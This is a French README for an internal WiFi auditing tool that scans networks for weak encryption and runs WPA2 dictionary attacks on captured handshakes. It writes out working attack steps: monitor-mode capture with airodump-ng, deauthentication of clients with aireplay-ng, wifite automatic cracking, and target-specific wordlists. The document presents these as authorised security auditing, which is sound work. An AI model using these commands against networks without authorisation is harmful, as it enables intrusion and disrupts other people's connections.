# WiFi Auditor — Outil d'Audit de Securite Sans Fil

Outil interne pour evaluer la securite des reseaux WiFi de l'entreprise et tester la robustesse des mots de passe WPA2.

> **Usage exclusivement autorise sur les reseaux et infrastructures de votre entreprise.**

---

## Deux modes de fonctionnement

| Mode | Ce qu'il fait | Hardware requis |
|---|---|---|
| `scan` | Enumere les reseaux visibles, evalue leur chiffrement, detecte les configs dangereuses, genere un rapport PDF | Carte WiFi standard (aucun materiel special) |
| `crack` | Teste un mot de passe WPA2 par attaque dictionnaire sur un fichier `.cap` | Fichier `.cap` capturé au préalable |

---

## Installation

**Prerequis :** Python 3.10+

```bash
# Depuis le dossier WiFi_Auditor/
pip install -r requirements.txt
```

> **Pour le mode `crack` uniquement :** installer aussi **Npcap** (https://npcap.com)
> C'est la librairie reseau que scapy utilise sur Windows pour lire les fichiers .cap.

---

## MODE SCAN — Audit des reseaux visibles

### Utilisation de base

```bash
python main.py scan
```

Scanne tous les reseaux WiFi visibles, evalue leur securite et genere `rapport_wifi_audit.pdf`.

### Options disponibles

```bash
python main.py scan [options]

  -o FICHIER        Nom du rapport PDF (defaut : rapport_wifi_audit.pdf)
  --auditeur NOM    Nom de l'auditeur a mentionner dans le rapport
  --no-report       Afficher uniquement les resultats, pas de PDF
  -v, --verbose     Afficher le detail de chaque probleme detecte
```

### Exemples concrets

```bash
# Scan rapide sans rapport
python main.py scan --no-report

# Scan complet avec rapport signe
python main.py scan --auditeur "Jean Dupont" -o audit_siege_14062026.pdf

# Scan detaille (voir tous les findings)
python main.py scan -v --auditeur "Marie Martin"
```

### Ce que le scan detecte

| Probleme | Niveau | Signification |
|---|---|---|
| Reseau ouvert (pas de mot de passe) | CRITIQUE | N'importe qui peut se connecter |
| Chiffrement WEP | CRITIQUE | Casse en quelques minutes, ne protege rien |
| WPA-Personal (TKIP) | ELEVE | Protocole desuet, vulnerable |
| WPA2 avec TKIP au lieu de AES | MOYEN | Mode mixte qui reduit la securite |
| SSID par defaut (Livebox, TP-Link...) | MOYEN | Mot de passe souvent previsible |
| Signal tres fort (>80%) | INFO | Visible depuis la voie publique |

### Lire les resultats dans le terminal

```
[!!!] MonReseau_open      aa:bb:cc:dd:ee:ff  Open              Signal:72%  [CRITIQUE]
[!]   TP-Link_A3F2        11:22:33:44:55:66  WPA-Personal      Signal:55%  [ELEVE]
[~]   Livebox-ABCD        77:88:99:aa:bb:cc  WPA2-Personal     Signal:45%  [MOYEN]
[OK]  BureauPrincipal     dd:ee:ff:00:11:22  WPA2-Personal     Signal:80%  [OK]
```

---

## MODE CRACK — Test de solidite des mots de passe WPA2

Ce mode necessite un fichier `.cap` contenant un **4-way handshake** WPA2 capturé.

### Comment obtenir un fichier .cap

Le fichier `.cap` ne peut pas etre capture sur Windows sans materiel specifique.
Voici les deux methodes utilisees par les auditeurs :

**Methode 1 : Kali Linux (recommandee)**
```bash
# Sur une machine Kali Linux (VM ou dual boot)
airmon-ng start wlan0           # activer le mode moniteur
airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon
# Attendre qu'un client se connecte (ou forcer une deconnexion)
aireplay-ng --deauth 1 -a AA:BB:CC:DD:EE:FF wlan0mon
# Le fichier capture-01.cap est genere automatiquement
```

**Methode 2 : Wifite (plus simple)**
```bash
# Sur Kali Linux
wifite --wpa --dict /usr/share/wordlists/rockyou.txt
# Wifite capture et craque automatiquement
```

Ensuite **transferez le fichier `.cap`** sur votre PC Windows et utilisez notre outil.

### Utilisation de base

```bash
python main.py crack -f capture.cap -w wordlists/common.txt
```

### Options disponibles

```bash
python main.py crack -f FICHIER.cap -w WORDLIST.txt [options]

  -f FICHIER.cap    Fichier de capture contenant le handshake (obligatoire)
  -w WORDLIST.txt   Fichier wordlist, un mot de passe par ligne (obligatoire)
  -o FICHIER        Nom du rapport PDF (defaut : rapport_wifi_crack.pdf)
  --auditeur NOM    Nom de l'auditeur pour le rapport
  --no-report       Pas de rapport PDF
```

### Exemples concrets

```bash
# Test avec la wordlist integree (600 mots courants)
python main.py crack -f capture.cap -w wordlists/common.txt

# Test avec rockyou.txt (14 millions de mots, plus lent)
python main.py crack -f capture.cap -w rockyou.txt --auditeur "Jean Dupont"

# Rapport avec nom de fichier personnalise
python main.py crack -f handshake_bureau.cap -w wordlists/common.txt \
  -o "rapport_crack_bureau_14062026.pdf" --auditeur "Marie Martin"
```

### Progression en temps reel

```
[*] Attaque sur : MonReseau_bureau  (AP aa:bb:cc:dd:ee:ff)
        5 000 /  14 344 391  ( 0.0%)  dernier : password123
       15 000 /  14 344 391  ( 0.1%)  dernier : azerty123
      ...

[!!!] MOT DE PASSE TROUVE : wifi2024!
      15 847 tentatives en 42.3s (374 mots/s)
```

### Wordlists recommandees

| Wordlist | Taille | Ou la trouver | Quand l'utiliser |
|---|---|---|---|
| `wordlists/common.txt` | 600 mots | Incluse dans l'outil | Test rapide, mots courants |
| `rockyou.txt` | 14 millions | Kali Linux (`/usr/share/wordlists/`), GitHub | Test approfondi |
| Wordlist personnalisee | Variable | A creer selon le contexte | Si vous connaissez des infos sur la cible (nom de l'entreprise, ville, annee...) |

> **Astuce :** Pour creer une wordlist personnalisee avec des variantes du nom de l'entreprise :
> ```
> MonEntreprise2024
> monentreprise1
> Entreprise2024!
> entreprise@123
> ```

### Vitesse de traitement

Sur un CPU standard, l'outil teste environ **300-500 mots/seconde**.

| Wordlist | Temps estime |
|---|---|
| 600 mots (common.txt) | < 2 secondes |
| 10 000 mots | ~25 secondes |
| 1 million de mots | ~35 minutes |
| rockyou.txt (14M) | ~8 heures |

> **Pour les grandes wordlists**, il est conseille d'utiliser **hashcat** avec GPU
> qui peut tester plusieurs millions de mots par seconde.

---

## Structure du projet

```
WiFi_Auditor/
  main.py          Point d'entree CLI (modes scan et crack)
  scanner.py       Enumeration des reseaux via Windows netsh
  auditor.py       Evaluation de la securite de chaque reseau
  cap_parser.py    Extraction du handshake WPA2 depuis un .cap
  cracker.py       Attaque dictionnaire WPA2 (PBKDF2-HMAC-SHA1)
  reporter.py      Generation des rapports PDF en francais
  requirements.txt Dependances Python
  wordlists/
    common.txt     600 mots de passe WiFi les plus courants
```

---

## Chaine d'audit complete (workflow employe)

```
1. Lancer le SCAN
   python main.py scan --auditeur "Votre Nom"
   -> Identifier les reseaux avec chiffrement faible ou SSID par defaut

2. Pour chaque reseau suspect -> capturer le handshake (sur Kali Linux)
   airmon-ng / airodump-ng / aireplay-ng

3. Transférer le .cap sur Windows et lancer le CRACK
   python main.py crack -f capture.cap -w rockyou.txt --auditeur "Votre Nom"

4. Archiver les rapports PDF et les transmettre au responsable securite
```

---

## Bonnes pratiques pour les auditeurs

1. **Autorisation ecrite obligatoire** avant tout test, meme sur les reseaux de l'entreprise.
2. **Ne tester qu'en heures creuses** pour minimiser l'impact sur les utilisateurs.
3. **Documenter chaque session** avec la date, l'heure et le perimetre audite.
4. **Ne jamais diffuser les mots de passe trouves** - les noter uniquement dans le rapport PDF securise.
5. **Changer immediatement** tout mot de passe decouvert et en informer le responsable IT.
6. **Supprimer les fichiers .cap** apres l'audit - ils contiennent des donnees sensibles.